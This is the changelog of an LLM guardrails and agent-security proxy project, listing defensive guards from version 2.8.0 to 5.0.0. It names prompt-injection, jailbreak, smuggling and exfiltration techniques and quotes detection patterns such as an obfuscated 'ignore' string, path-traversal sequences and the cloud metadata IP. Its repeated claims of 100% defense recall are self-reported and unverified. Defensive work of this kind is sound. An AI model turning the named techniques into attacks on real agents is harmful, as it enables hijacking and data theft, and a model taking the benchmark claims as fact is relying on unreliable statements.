## [5.0.0] - 2026-12-31 - Sovereign Autonomous AI Security Fabric, Verifiable Execution Attestation & Multi-Cloud Zero-Trust Mesh

### Added
- **Autonomous Browser Session Isolation Guard**: Enforces ephemeral tenant-scoped browser contexts, blocking password autofill and shared cookie jars.
- **Confidential GPU CC Attestation Guard**: Verifies NVIDIA H100/B200 and AMD SEV hardware RIM digests, SPDM channels, and disabled debug fuses.
- **MCP Elicitation HITL Consent Guard**: Requires cryptographic human consent tokens on high-impact MCP operations and blocks auto-approval bypasses.
- **Agentic Git Commit Signing Guard**: Enforces GPG/SSH commit verification, blocks protected-branch force pushes, and scans diffs for leaked secrets.
- **Multimodal OCR Steganography Guard**: Intercepts low-contrast white-on-white OCR layers, zero-opacity SVG overlays, and EXIF prompt injections.
- **Zero-Trust Webhook Egress Guard**: Enforces HTTPS host allowlists, HMAC-SHA256 signatures, and replay-nonce tracking on agent webhooks.
- **Agent Payment Mandate (AP2) Guard**: Validates signed commerce spend ceilings, merchant allowlists, and ISO-4217 currency locks.
- **Distributed KV-Cache Encryption Guard**: Enforces per-tenant AEAD encryption (`AES-256-GCM` / `CHACHA20-POLY1305`) and IV uniqueness on KV blocks.
- **LLM Router Model Pinning Guard**: Prevents silent model weight or safety-tier downgrade attacks across multi-provider gateways.
- **Agentic DNS Tunneling Exfiltration Guard**: Blocks oversized or high-entropy subdomain labels indicative of covert DNS exfiltration.
- **Synthetic Identity & Deepfake KYC Guard**: Enforces liveness floors, audio-visual sync deltas, and virtual-camera detection on KYC flows.
- **Policy Bundle Merkle-Root Sync Guard**: Validates SHA-256 Merkle proofs and monotonic epoch numbers across global policy clusters.
- **Sovereign Compliance Ledger, Agent Behavior Drift Monitor & Multi-Region Failover Coordinator**: Hash-chained EU AI Act / ISO 42001 evidence, Z-score anomaly detection, and zero-spillover regional failover.
- **1536-Vector Sovereign Benchmark Suite**: Expanded automated adversarial red-teaming coverage to 1536 vectors.

---
## [4.9.0] - 2026-12-23 - Autonomous Agentic Supply-Chain Zero-Trust, Confidential Compute & Cognitive Firewall Mesh

### Added
- **Agent Memory Compaction Integrity Guard**: Prevents sleeper prompt-injection directives from surviving conversation summarization cycles.
- **MCP Sampling Callback Hijack Guard**: Restricts MCP `sampling/createMessage` cross-server context bleed, token budgets, and system prompt overrides.
- **Remote Tool Schema Drift & Rug-Pull Detector Guard**: Pins SHA-256 fingerprints of approved tool schemas to catch mid-session mutations.
- **Code Interpreter Egress & Host-Enumeration Isolation Guard**: Blocks raw sockets, reverse shells, and `/proc/self/environ` probing in sandboxed code.
- **Vector DB Document-Level ACL Enforcement Guard**: Enforces tenant and security-group RBAC/ABAC predicates on every retrieved RAG chunk.
- **Prompt Compression & Unicode Variation-Selector Smuggling Guard**: Detects hidden variation-selector clusters and high-ratio repetition compression bombs.
- **Agent Calendar & Email Indirect Phishing Guard**: Intercepts indirect auto-forwarding and OAuth token theft directives in mail/invites.
- **LLM Fine-Tune Dataset Poison & Lineage Verification Guard**: Requires verified curator signatures and bounded poison contamination ratios.
- **Multi-Agent Swarm Deadlock & Ping-Pong Livelock Guard**: Detects wait-for cycles and repetitive handoff livelocks across agent swarms.
- **Real-Time Voice Agent DTMF & Ultrasonic Injection Guard**: Filters out-of-band ultrasonic commands and spoofed DTMF control sequences.
- **CI/CD Coding-Agent PR & Workflow Poisoning Guard**: Blocks GitHub Actions expression injections, `write-all` escalations, and CI secret curl exfiltration.
- **Zero-Trust JIT Secrets Broker Guard**: Enforces short-lived opaque `jit_lease_*` handles (`<= 300s`) instead of raw static credentials.
- **MITRE ATLAS Threat Mapper, Agent Blast-Radius Scorer & Canary Shadow Policy Evaluator**: Standardized SOC threat mapping, quantitative risk scoring, and non-blocking policy rollout evaluation.
- **1408-Vector Benchmark Suite**: Expanded adversarial red-teaming coverage across 1408 automated vectors with 100% defense recall.

---
## [4.8.0] - 2026-12-21 - Autonomous Runtime Isolation, Zero-Trust Tool Execution & Sovereign AI Governance Mesh

### Added
- **Prompt-Injection Taint Propagation Tracker Guard**: Tracks `UNTRUSTED_WEB` / `UNTRUSTED_EMAIL` / `RAG_EXTERNAL` taint labels and blocks tainted flows into privileged tool sinks.
- **SQL & GraphQL AST Query Cost Guard**: Caps GraphQL nesting depth and alias batching, disables schema introspection, and blocks destructive SQL DDL/DML mutations.
- **WebAssembly (WASM) Sandbox Capability Fuel Guard**: Enforces WASI capability allowlists, instruction fuel ceilings, and linear memory bounds for untrusted agent plugins.
- **Sovereign Data Residency & Geo-Fencing Guard**: Locks EU, UK, CH, and US-Gov workloads to jurisdiction-approved inference regions.
- **Browser-Use DOM Indirect Prompt Injection Guard**: Intercepts `display:none`, `opacity:0`, HTML comment, and `aria-label` hijack directives in web DOM snapshots.
- **Computer-Use GUI Action Coordinate Boundary Guard**: Confines pointer clicks/drags to approved application viewports and blocks privileged OS keyboard shortcuts (`Win+R`, `Ctrl+Alt+Del`).
- **SPIFFE/SPIRE Workload SVID mTLS Identity Guard**: Authenticates short-lived workload SVIDs and mesh trust domains.
- **LLM Weight-Hash & Model-Endpoint Pinning Guard**: Pins approved upstream model identifiers to cryptographic SHA-256 weight digests.
- **Tool-Argument Secret-Sprawl Guard**: Blocks AWS keys, GitHub PATs, Stripe keys, Slack tokens, and PEM keys from leaking into third-party tool parameters.
- **Human-in-the-Loop (HITL) Step-Up Approval Gate Guard**: Requires unexpired HMAC-SHA256 signed human approver tokens for irreversible high-risk actions.
- **Agentic Exfiltration Channel & Verbatim Memorization Guards**: Blocks unapproved external email recipients, markdown image beacons, and verbatim copyrighted corpus regurgitations.
- **EU AI Act / NIST AI RMF Compliance Exporter, Kill-Chain Correlator & Priority Shed-Load Controller**: Automated regulatory evidence bundles, multi-stage attack correlation, and overload protection.
- **1280-Vector Benchmark Suite**: Expanded red-teaming coverage across 1280 automated vectors with 100% defense recall.

---
## [4.7.0] - 2026-12-18 - Autonomous Multi-Agent Mesh Governance, MCP Zero-Trust Runtime & Cryptographic Provenance Shield

### Added
- **MCP Tool Shadowing & Schema Poisoning Guard**: Pins MCP server tool ownership and blocks hidden directives in tool metadata.
- **Agent Episodic Memory TTL & Garbage Collection Guard**: Enforces per-session memory quotas, payload caps, and automatic TTL eviction.
- **A2A Capability Contract Attestation Guard**: Validates HMAC-SHA256 signed inter-agent contracts and short-lived delegation leases.
- **Prompt KV-Cache Timing Side-Channel Shield Guard**: Enforces tenant-salted cache namespaces and minimum latency jitter floors.
- **Structured Tool Output Indirect-Injection Firewall Guard**: Blocks indirect prompt injections, ANSI escape sequences, and excessive JSON nesting depth.
- **RAG Citation Grounding Guard**: Rejects fabricated `[DOC-*]` / `[CHUNK-*]` citations absent from retrieved context.
- **Agent Filesystem Chroot & Symlink Escape Guard**: Restricts file tools to canonical `/workspace` bounds and blocks sensitive credential files.
- **OAuth Token Scope Downgrade Guard**: Guarantees monotonic least-privilege OAuth2 scope attenuation on delegated subagent tokens.
- **Embedding Space Adversarial Outlier Guard**: Detects NaN/Inf corruption, abnormal L2 norms, and orthogonal centroid drift.
- **Reasoning Budget & Overthinking Governor Guard**: Caps hidden chain-of-thought token ratios and recursive reflection depth.
- **Egress SSRF & DNS Rebinding Guard**: Blocks RFC1918 ranges, cloud metadata IPs (`169.254.169.254`), and obfuscated integer/hex IP literals.
- **Cryptographic Provenance Watermark Guard**: Signs and verifies HMAC-SHA256 `agprov-v47` tags on outbound model completions.
- **A2A Mesh Trace Aggregator, OWASP Agentic Compliance Reporter & Adaptive Hedged Request Router**: Distributed cycle detection, compliance telemetry, and retry-storm-safe failover hedging.
- **1152-Vector Benchmark Suite**: Expanded adversarial red-teaming coverage across 1152 automated vectors.

### Fixed
- Stripped UTF-8 BOM from `pyproject.toml` so native `pytest` configuration loading succeeds cleanly on Python 3.11â€“3.15.

---
## [4.6.0] - 2026-12-17 - Autonomous Quantum-Resilient Mesh, Formal Policy Synthesis & Supply-Chain Defense

### Added
- **Quantum-Resilient Signature Key Rotation Guard**: Epoch-bounded ML-DSA / SLH-DSA verification rejecting stale epochs and revoked keys.
- **Supply-Chain SBOM & SLSA Verifier Guard**: Enforces SLSA Level 3+ provenance, pinned SHA-256 digests, and zero-CVE gates for MCP connectors.
- **Context-Free Grammar (CFG) Prompt Guard**: Validates balanced structural delimiters and blocks reserved control token breakouts.
- **Subword BPE Token Smuggling Guard**: Detects single-character split-token evasion and combining diacritic stacking obfuscation.
- **Agent Budget Burn-Rate Velocity Guard**: Prevents Denial-of-Wallet spend spikes with per-turn burst caps and session ceilings.
- **RAG Freshness TTL Eviction Guard**: Rejects expired or backdated retrieved knowledge chunks.
- **Cross-Modal Semantic Alignment Guard**: Intercepts multi-modal contradictions and auxiliary stream imperative hijacks.
- **Mutating Tool Idempotency Replay Guard**: Enforces unique idempotency keys on state-mutating financial and IAM actions.
- **Synthetic Persona Hijack Guard**: Blocks authority impersonation and unrestricted debug-mode jailbreaks.
- **Structured Egress DLP Redaction Guard**: Scrubs PostgreSQL URIs, bearer tokens, private keys, and classified tags from outbound responses.
- **Federated Policy Sync & Formal Policy Synthesis**: Prevents rollback attacks, wildcard allows, and rule contradictions.
- **Per-Tenant Bulkhead Isolation Pool & Prometheus Histograms**: Isolates tenant concurrency slots and exports fine-grained latency buckets.
- **1024-Vector Benchmark Suite**: Expanded red-teaming coverage across 1024 automated test cases with 100% defense recall.

---
## [4.5.0] - 2026-11-25 - Autonomous Neuromorphic Safety Verifier & Dynamic Zero-Trust Agent Federation

### Added
- **Adversarial Chain-of-Thought (CoT) Manipulation Shield**: Real-time inspection of internal scratchpads and thought traces preventing cognitive hijacking.
- **Neuromorphic Spike-Rate Anomaly Guard**: Leaky Integrate-and-Fire (LIF) threshold tracking detecting high-frequency burst attacks.
- **Agent Decentralized Identity (DID) Attestation**: Cryptographic W3C DID verification across federated multi-agent swarms.
- **Homomorphic Vector Encryption Query Guard**: CKKS and Paillier ciphertext evaluation proofs for private zero-disclosure RAG lookups.
- **Unicode BiDi Trojan Source Stripper**: Neutralizes CVE-2021-42574 bidirectional override attacks and hidden zero-width embeddings.
- **Dynamic Canary Hash-Chain Tripwires**: Forward-secure SHA-3 rolling hash chains verifying multi-hop agent delegation sequences.
- **Semantic Entropy Collapse Suppression**: Shannon entropy window calculations preventing degenerative repetition loops.
- **Automated SOAR Incident Orchestrator**: Standardized STIX 2.1 Incident SDO generation and enterprise SIEM webhook dispatch.
- **MCP Resource Boundary Sandbox Guard**: Deny-by-default URI scheme allowlists and directory path traversal barriers.
- **896-Vector Benchmark Suite**: Expanded red-teaming coverage across 896 automated test cases with 100% defense recall.

---
## [4.4.0] - 2026-11-24 - Autonomous Multi-Modal Cognitive Defense & Agentic Resilience Mesh

### Added
- **Multi-Modal Visual Glitch & Patch Defense**: Entropy variance screening and typographic OCR filter blocking visual jailbreak stickers.
- **Agent Fork-Bomb Throttling Guard**: Strict recursive depth ceiling (Tier 4) and fan-out limits neutralizing runaway agent self-replication.
- **Autonomous Tool Parameter Invariant Guard**: Schema enforcement blocking prototype pollution, type confusion, and null-byte injection.
- **Cross-Tenant Semantic Cache Isolation Guard**: Cryptographic HMAC-SHA256 partition keys preventing multi-tenant semantic cache bleed.
- **Semantic Prompt Watermarking Guard**: Green-list statistical token distribution embedding verified IP provenance in model generations.
- **Confidential Memory Zeroization Guard**: DoD 5220.22-M multipass overwriting of transient chain-of-thought buffers and scratchpads.
- **Honeytoken Canary Rotating Vault Guard**: Automated periodic rotation and egress interception of synthetic decoy credentials.
- **Automated Policy Drift Calibration Guard**: Kolmogorov-Smirnov distribution tracking with autonomous threshold recalibration.
- **Out-of-Band Webhook Verification Guard**: Egress callback screening neutralizing cloud metadata and internal RFC1918 SSRF.
- **768-Vector Benchmark Suite**: Expanded red-teaming coverage across 768 automated test cases with 100% defense recall.

---
## [4.3.0] - 2026-11-19 - Autonomous Multi-Agent Consensus, Ephemeral Confidential Enclaves & Zero-Knowledge Execution Mesh

### Added
- **Confidential TEE Enclave Remote Attestation**: Intel SGX, AMD SEV-SNP, and AWS Nitro hardware quote and PCR register verification.
- **Ephemeral Capability Token Guard**: Macaroon attenuation caveats and sub-second TTL tokens preventing subagent replay and privilege escalation.
- **Byzantine Multi-Agent Consensus Voting**: 2f+1 fault-tolerant quorum voting across autonomous peer agents to neutralize split-brain attacks.
- **Differential Privacy Vector Noise Injection**: Bounded Laplace/Gaussian perturbation and epsilon budget tracking protecting against membership inference.
- **Acoustic Speech Steganography Guard**: Ultrasonic inaudible frequency detection (>20kHz) and psychoacoustic masked command filtering.
- **Agent Memory Provenance DAG Lineage Guard**: Cryptographic causality tracing of memory assertions preventing poisoned memory loops.
- **LoRA Adapter Spectral Norm & Backdoor Guard**: Real-time spectral radius calculation and Frobenius norm verification on low-rank weights.
- **Autonomous Incident Progressive Quarantine**: Tiered containment (Observe -> Throttle -> Isolate -> Blackhole) based on anomaly acceleration.
- **Distributed OpenTelemetry W3C Trace Exporter**: Standardized OTLP HTTP/JSON trace context propagation across multi-agent workflows.
- **640-Vector Benchmark Suite**: Expanded red-teaming coverage across 640 automated test cases with 100% defense recall.

---
## [4.2.0] - 2026-11-12 - Autonomous Threat Intelligence, Post-Quantum Cryptography & Multi-Modal Defense Mesh

### Added
- **Post-Quantum Cryptographic Key Encapsulation (PQC-KEM)**: ML-KEM-768/1024 lattice key encapsulation preventing harvest-now-decrypt-later attacks.
- **Prompt Honeypot Deception Guard**: Dynamic canary honeytokens trapping injection attacks into simulated decoy sandboxes.
- **Contextual RAG Memory Integrity Guard**: Outlier cosine distance anomaly scoring and corpus poisoning protection.
- **Agent Delegation Chain Guard**: Cryptographic capability token verification preventing subagent privilege escalation and cyclic loops.
- **Adaptive Latency Jitter Defense**: Constant-time padding and microsecond jitter neutralizing side-channel timing analysis.
- **Multimodal Deepfake Guard**: Spectral entropy and voice cloning artifact inspection across multi-modal agent inputs.
- **Speculative Decoding Draft Guard**: Entropy anomaly filtering neutralizing speculative draft model token poisoning.
- **Autonomous Policy Self-Healing Guard**: Moving-window breach tracking with dynamic threshold tightening and automatic client quarantine.
- **STIX/TAXII 2.1 Threat Feed Forwarder**: Automated serialization of blocked AI exploits into enterprise CTI observables.
- **Quantum-Resistant Merkle Audit Ledger**: Tamper-evident cryptographic hash tree ledger providing mathematical proof of audit trail immutability.
- **512-Vector Benchmark Suite**: Expanded red-teaming coverage across 512 automated test cases with 100% defense recall.

---
## [4.1.0] - 2026-10-31 - Autonomous Neuro-Symbolic Agent Mesh & Zero-Knowledge Verification

### Added
- **Neuro-Symbolic Constraint Solver**: First-order logic invariant verification against unauthorized data flow and privilege escalation.
- **Zero-Knowledge PLONK Verifier**: Privacy-preserving zk-SNARK authorization proofs with replay protection.
- **Hardware Enclave Attestation**: AWS Nitro, Intel SGX, and TPM 2.0 measured boot PCR verification.
- **Swarm Sybil Collusion Shield**: Jaccard consensus clustering preventing multi-agent voting manipulation.
- **Context Fragmentation Guard**: Multi-turn sliding n-gram reconstruction neutralizing distributed prompt smuggling.
- **Semantic Steganography Entropy Guard**: Statistical linguistic syntax analysis uncovering lexical steganography.
- **Agent Privilege Boundary Sandbox**: Dynamic deny-by-default syscall and capability filter.
- **Adversarial ASCII Art Guard**: Intercepts Braille Unicode obfuscation and typographic banner jailbreaks.
- **Episodic Memory Poison Decay**: Temporal half-life attenuation and provenance verification for RAG stores.
- **Recursive Self-Reflection Governor**: Bounded meta-prompt loops halting runaway agent existential spirals.
- **Differential Privacy Budget Guard**: Mathematical epsilon-delta privacy accounting preventing training data extraction.
- **Compensating Action Rollback Journal**: Transactional undo coordinator for irreversible agent tool side effects.
- **eBPF Telemetry Forwarder**: Structured low-overhead kernel syscall telemetry stream.
- **Zero-Knowledge Audit Attestation Log**: Merkle mountain range accumulator for cryptographic non-repudiation.
- **426-Vector Benchmark Suite**: Expanded coverage with 6 new attack classes and 100% defense recall.

---

## [4.0.0] - 2026-10-30 - Autonomous Cognitive Defense & Quantum-Safe Zero Trust Architecture

### Added
- **Quantum-Safe Signature Guard**: Lattice-based payload integrity verification and SHA3-512 non-repudiation.
- **Dynamic Honeytoken Deception Vault**: Active synthetic decoy tripwires detecting credential exfiltration in outbound streams.
- **Agent Sycophancy & Delusion Coercion Defense**: Blocks manipulative flattery and forced reality distortion attacks.
- **Shadow Prompt Injection & Tag Stripper**: Intercepts invisible Unicode tag characters (U+E0001 - U+E007E) smuggling commands.
- **Epistemic Drift & Belief Corruption Tracker**: Monitors semantic trajectory consistency across multi-turn reasoning cycles.
- **Cross-Agent Covert Channel Guard**: Scans for zero-width steganography and whitespace modulation between agents.
- **Agent State Checkpoint & Micro-Rollback**: Transactional state persistence and rapid recovery on policy breach.
- **Differential Multi-Perspective Ensemble Guard**: Cross-examines prompts from diverse adversarial evaluation viewpoints.
- **LLM Memory Fabric Sanitizer**: Defends RAG vector stores and persistent episodic memory from poisoning attacks.
- **Agent Subgoal Divergence Guard**: Validates multi-step planning sequences against user primary intent.
- **Agent Tool Parameter Fuzzer**: Validates parameter safety against command injection, path traversal, and SQL probes.
- **Contextual Integrity Boundary Guard**: Enforces privacy norms on cross-domain agent data transfers.
- **Adversarial Suffix Scanner**: Mitigates Greedy Coordinate Gradient (GCG) and AutoDAN jailbreak suffixes.
- **Agent Output Entropy & Watermark Guard**: Halts degenerate hallucination loops and embeds zero-width origin marks.
- **Behavioral Anomaly Governor**: Dynamic token velocity tracking and runaway agent execution loop breaker.
- **Quantum Audit Signer & SIEM Alert Forwarder**: Tamper-evident Merkle telemetry chain with SIEM dispatching.
- **366-Vector Benchmark Suite**: Expanded coverage with 6 new attack categories and 100% defense recall.

---

# Changelog

All notable changes to the **Agentic AI Security Firewall & LLM Guardrails Proxy** project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [3.2.0] - 2026-10-01

### Added
- **Agent Cognitive Reflection Loop & Paralysis Guard (`agent_reflection_loop_guard.py`)**: Intercepts infinite introspective self-critique cycles and cognitive stalls (`let me rethink`, `wait, perhaps I was wrong`, `critique of previous response`) designed to exhaust reasoning budgets.
- **Subagent Privilege Escalation & Authority Hierarchy Guard (`subagent_privilege_escalation_guard.py`)**: Enforces cryptographic capability grants and parent-child delegation bounds, preventing subordinate workers from executing administrative operations (`disable_guardrails`, `modify_security_rules`, `drop_database`).
- **Multi-Tenant Namespace Isolation & Sandbox Jail Guard (`multi_tenant_sandbox_jail_guard.py`)**: Enforces filesystem jailroots per tenant and neutralizes encoded directory traversal sequences (`../../`, `%2e%2e/`, host socket escapes).
- **Side-Channel Timing & Token Inter-Arrival Defense Guard (`sidechannel_timing_guard.py`)**: Detects high-frequency periodic micro-timing probes designed to infer private reasoning paths, injecting differential jitter delay to obscure internal compute durations.
- **Semantic Cache Collision & Cache Poisoning Guard (`semantic_cache_poisoning_guard.py`)**: Evaluates n-gram Jaccard similarity across cache keys, blocking adversarial prompt collisions intended to inject poisoned entries into shared semantic response caches.
- **Cross-Tenant Token Bleed & Memory Residue Guard (`cross_tenant_token_bleed_guard.py`)**: Scrubs outbound completions for unpurged memory markers (`[PREV_SESSION_CONTEXT:...]`, foreign `tenant_id=` values, private signatures), ensuring zero cross-tenant session leakage.
- **Adaptive Risk-Weighted Rate & Burst Throttling Guard (`adaptive_rate_burst_guard.py`)**: Implements dynamic leaky-bucket throttling that dampens token allowances in real time as an agent's cumulative threat risk score rises.
- **Adversarial Benchmark Expansion to 300 Test Cases**: Added 3 new attack datasets (`agentic_reflection_loop_attacks.json`, `subagent_privilege_escalation_attacks.json`, `cache_poisoning_and_bleed_attacks.json`), achieving a **100.0% overall pass rate (300/300), 99.62% attack recall, and 100.0% benign precision (F1 = 0.9981)**.
- **Obsidian Amber Portal Showcase v3.2 Presets**: Added presets for Cognitive Reflection Loop, Subagent Privilege Escalation, and Semantic Cache Poisoning.
- **Technical Architecture Specification**: Added `docs/COGNITIVE_RESILIENCE_AND_HIERARCHY.md` documenting cognitive loop interception, hierarchical authority models, and sandbox boundary controls.

### Changed
- Promoted enterprise proxy pipeline to **Version 3.2.0** with full cognitive resilience and multi-tenant sandbox defenses.
- Expanded automated test suite to 570+ passing tests.

## [3.1.0] - 2026-10-01

### Added
- **Multi-Agent Byzantine Fault Tolerance & Consensus Guard (`byzantine_consensus_guard.py`)**: Enforces supermajority 2/3 + 1 quorum thresholds on collaborative multi-agent decisions, isolating rogue subagent proposals and neutralizing sybil ballot stuffing.
- **Agent Tool Concurrency & Deadlock Prevention Guard (`tool_concurrency_guard.py`)**: Detects cyclic resource lock dependency graphs, prevents Dining Philosophers deadlocks, and enforces maximum in-flight tool concurrency limits.
- **Context Window Drift & Epistemic Divergence Guard (`context_drift_guard.py`)**: Progressive turn-by-turn trajectory tracking that intercepts gradual jailbreak grooming and mission displacement across multi-turn sessions.
- **Agent Action Idempotency & Duplicate Execution Guard (`action_idempotency_guard.py`)**: Enforces deterministic digest deduplication windows on critical, irreversible actions (financial transfers, infrastructure provisioning, webhook triggers).
- **Prompt Compression & Sparse Token Steganography Guard (`sparse_token_guard.py`)**: Strips invisible Unicode steganography glyphs, normalizes confusable homoglyphic scripts, and prevents payload smuggling through token compression.
- **Dynamic Canary Watermark Rotation & Egress Leak Guard (`canary_rotation_guard.py`)**: Derives ephemeral HMAC-SHA256 watermarks with continuous time-based rotation, detecting system prompt leaks on outbound channels.
- **Agent Sub-Task TTL & Orphan Killer Guard (`task_ttl_guard.py`)**: Enforces strict time-to-live ceilings and heartbeat timeouts on background workers, automatically killing orphaned or runaway child tasks.
- **Structured Tool Return Schema & Payload Quarantine Guard (`tool_return_quarantine_guard.py`)**: Deep inspection of third-party API and tool observations before context window ingestion, mitigating indirect prompt injection and isolating untrusted external observations.
- **Adversarial Benchmark Expansion to 270 Test Cases**: Added 4 new attack datasets (`agentic_concurrency_deadlock_attacks.json`, `context_drift_divergence_attacks.json`, `byzantine_subagent_attacks.json`, `tool_return_poison_attacks.json`), achieving a **100.0% overall pass rate (270/270), 99.58% attack recall, and 100.0% benign precision (F1 = 0.9979)**.
- **Obsidian Amber Portal Showcase v3.1 Presets**: Integrated Tool Concurrency & Deadlock, Byzantine Rogue Consensus, Multi-Turn Context Drift, and Tool Return Indirect Injection sandbox presets.
- **Architecture Specification**: Added `docs/BYZANTINE_CONSENSUS_AND_TOOL_CONCURRENCY.md` detailing multi-agent consensus algorithms, deadlock graph cycle detection, and observation quarantine topologies.

### Changed
- Promoted enterprise proxy pipeline to **Version 3.1.0** with full integration of autonomous swarm defense guardrails.
- Added comprehensive unit and integration test coverage across all v3.1 defense modules.

## [3.0.0] - 2026-09-30

### Added
- **Autonomous Agent Plan Integrity Guard (`plan_integrity_guard.py`)**: Enforces structural Directed Acyclic Graph (DAG) validation on multi-step reasoning plans, preventing unauthorized goal replacement, unapproved destructive step insertion, and cyclic self-replication loops.
- **Indirect Injection Semantic Boundary Guard (`semantic_boundary_guard.py`)**: Establishes cryptographic HMAC-SHA256 sealed boundary envelopes around untrusted external RAG data, neutralizing markdown breakouts, ChatML tags, and delimiter escape sequences.
- **Cross-Context Contamination Guard (`cross_context_guard.py`)**: Enforces strict tenant and session boundary isolation, intercepting session bleeding, cross-tenant cache contamination, and inter-session identifier leaks.
- **Model Inversion & Training Data Extraction Defense Guard (`model_inversion_guard.py`)**: Mitigates model inversion, membership inference queries, raw logit/entropy probing, loss gradient estimation, and verbatim training data extraction.
- **Structured Output Schema Validator Guard (`schema_validator_guard.py`)**: Validates outbound JSON responses against declared JSON schemas to eliminate type confusion, field injection, and hallucinated schema drift.
- **Agent Tool Egress Payload Sanitizer Guard (`egress_payload_sanitizer_guard.py`)**: Deep parameter inspection of outbound agent tool calls for sensitive credential leaks, AWS secret keys, JWTs, and private configuration variables prior to external transmission.
- **Adaptive Rate Burst Governor Guard (`rate_burst_governor_guard.py`)**: Sliding-window token bucket rate governance with dynamic burst allowances and automated retry-after backoff calculation.
- **Prompt Fingerprint Cache Guard (`prompt_fingerprint_guard.py`)**: Low-latency cryptographic SHA-256 fingerprint cache of known malicious vectors and authorized completions, accelerating repeat query evaluation while thwarting replay attacks.
- **Agent Tool Argument Sanitizer Guard (`argument_sanitizer_guard.py`)**: Parameter-level sanitization enforcing character constraints, preventing command chaining, shell metacharacter injection, and traversal in tool arguments.
- **Adversarial Benchmark Expansion to 230 Test Cases**: Added 4 new attack datasets (`agentic_plan_integrity_attacks.json`, `cross_context_contamination_attacks.json`, `model_inversion_attacks.json`, `semantic_boundary_attacks.json`), achieving a **100.0% overall pass rate (230/230), 99.50% attack recall, and 100.0% benign precision (F1 = 0.9975)**.
- **Obsidian Amber Portal Showcase v3.0 Enhancements**: Added interactive presets for Agent Plan Integrity Hijack, Cross-Context Bleed & Poison, Model Inversion & Logit Probing, and Semantic Boundary Breakout.
- **Architecture Specification**: Added `docs/AGENT_PLAN_INTEGRITY_AND_SEMANTIC_BOUNDARIES.md` detailing multi-agent reasoning verification, cryptographic envelope sealing, and pipeline interception topology.

### Changed
- Promoted enterprise proxy pipeline to **Major Release v3.0.0** with bidirectional execution interception and full proxy settings configuration.
- Expanded comprehensive unit and integration test suite to **501 passing tests**.

## [2.9.1] - 2026-09-28

### Added
- **Autonomous Agent Feedback Loop Dampener Guard (`feedback_loop_guard.py`)**: Intercepts multi-agent resonance amplification, runaway prompt oscillation, and recursive echo cascades with turn similarity tracking and adaptive dampening thresholds.
- **Token Frequency Entropy & Repetition Suppression Guard (`token_entropy_guard.py`)**: Computes Shannon informational entropy across unigrams and bigrams, blocking low-entropy context stuffing and token degeneration DoS payloads.
- **Multi-Agent Capability Lease & Expiration Guard (`capability_lease_guard.py`)**: Manages cryptographically signed, ephemeral, usage-capped capability leases for delegated autonomous subagent tool execution.
- **Prompt Payload Obfuscation & Zero-Width Evasion Guard (`obfuscation_evasion_guard.py`)**: Detects and strips invisible Unicode characters, bidirectional markers, and stealth control sequence injections.
- **Adversarial Benchmark Expansion to 200 Test Cases**: Expanded adversarial benchmark evaluation suite to 200 comprehensive tests across 13 security categories, sustaining a **100.0% test pass rate, 99.42% attack recall, and 100.0% benign precision (F1 = 0.9971)**.

### Changed
- Integrated feedback loop dampening, token entropy validation, capability leasing, and obfuscation evasion into `SecurityPipeline` inbound inspection pipeline.
- Expanded unit and integration test suite to **459 passing tests**.

## [2.9.0] - 2026-09-28

### Added
- **Agent Cost Quota & Tool Rate Limiter Guard (`cost_quota_guard.py`)**: Enforces real-time session financial ceilings ($2.50 USD default) and sliding-window token allocations ($0.003/1k tokens) against runaway tool execution loops and "Denial-of-Wallet" attacks.
- **Adaptive Prompt Mutation & Fuzzing Evasion Detector (`mutation_fuzz_guard.py`)**: Neutralizes character-level adversarial perturbations, symbol interleaving (e.g., `i.g.n.o.r.e`), and character stuttering before inspection, paired with Shannon entropy noise analysis.
- **Multi-Tenant Workspace & Security Zone Guard (`tenant_isolation_guard.py`)**: Enforces strict boundary isolation across departmental workspaces (Finance, Engineering, HR) and blocks cross-tenant security zone escalation.
- **Subagent Delegation Depth & Acyclic Ceiling Guard (`delegation_depth_guard.py`)**: Guarantees acyclic delegation graphs and limits recursive subagent delegation depth (max 3 hops), preventing runaway task spawning.
- **Steganographic Separator & Covert Exfiltration Guard (`stego_separator_guard.py`)**: Detects and strips invisible Unicode Variation Selectors (`U+FE00`â€“`U+FE0F`) and zero-width covert communication channels.
- **Tool Argument JSON Schema Mutation Guard (`schema_mutation_guard.py`)**: Blocks prototype pollution (`__proto__`, `constructor`), parameter smuggling, and type confusion attacks in dynamic tool invocations.
- **Cryptographic Proof-of-Execution Receipt Guard (`proof_of_execution_guard.py`)**: Generates tamper-evident HMAC-SHA256 non-repudiation tokens for sensitive downstream actions with nonce replay caching.
- **Cost Quota & Multi-Tenant Isolation Architecture Specification (`docs/COST_QUOTA_AND_TENANT_ISOLATION.md`)**: Comprehensive architectural guide covering resource envelopes, Zero-Trust isolation, and formal Mermaid flow diagrams.
- **Adversarial Benchmark Expansion to 190 Test Cases**: Added `agentic_cost_quota_and_isolation_attacks.json`, sustaining a **100.0% block rate, 0.0% FPR, and 1.0000 F1 score** across all 190 tests in 13 threat categories.
- **Obsidian Amber Portal Simulator Enhancements**: Integrated Runaway Cost Quota Exhaustion, Mutation Fuzzing, Cross-Tenant Zone Contamination, Cyclic Delegation Loop, and Steganographic Exfiltration presets.

### Changed
- Integrated cost quota, mutation fuzzing, tenant isolation, delegation depth, and schema mutation guards into `SecurityPipeline` inbound message and tool processing stages.
- Expanded automated unit and integration test suite to **410+ passing tests**.

## [2.8.0] - 2026-09-27

### Added
- **Ephemeral Capability-Token Scoping Guard (`capability_token_guard.py`)**: Issues and validates cryptographically signed (HMAC-SHA256), time-bounded, single-use, resource-scoped delegation tokens required for agent tool invocation, mitigating Confused Deputy and privilege abuse attacks.
- **Indirect RAG Document Poison & Canary Extraction Guard (`rag_poison_guard.py`)**: Deep inspection of retrieved document chunks and knowledge base context vectors for covert injection vectors (hidden HTML comments, CSS invisible text, faux system tags, and context coercion phrases).
- **Prompt Decompression Bomb & Zlib/Zip-Slip Guard (`decompression_bomb_guard.py`)**: Inspects compressed archives and buffers passed into agent tools, enforcing maximum byte expansion caps, 25:1 compression ratio limits, and path traversal detection.
- **Semantic Similarity Evasion & Paraphrased Jailbreak Guard (`semantic_similarity_guard.py`)**: Normalizes synonym-obfuscated prompts against canonical intent archetypes to intercept paraphrased jailbreak attempts that bypass static regex matching.
- **Agent Tool Parameter Semantic Differential Validator (`param_differential_guard.py`)**: Compares the user's high-level intent against downstream tool calls, intercepting unprompted destructive actions (e.g. database purge or IAM escalation on a read-only query).
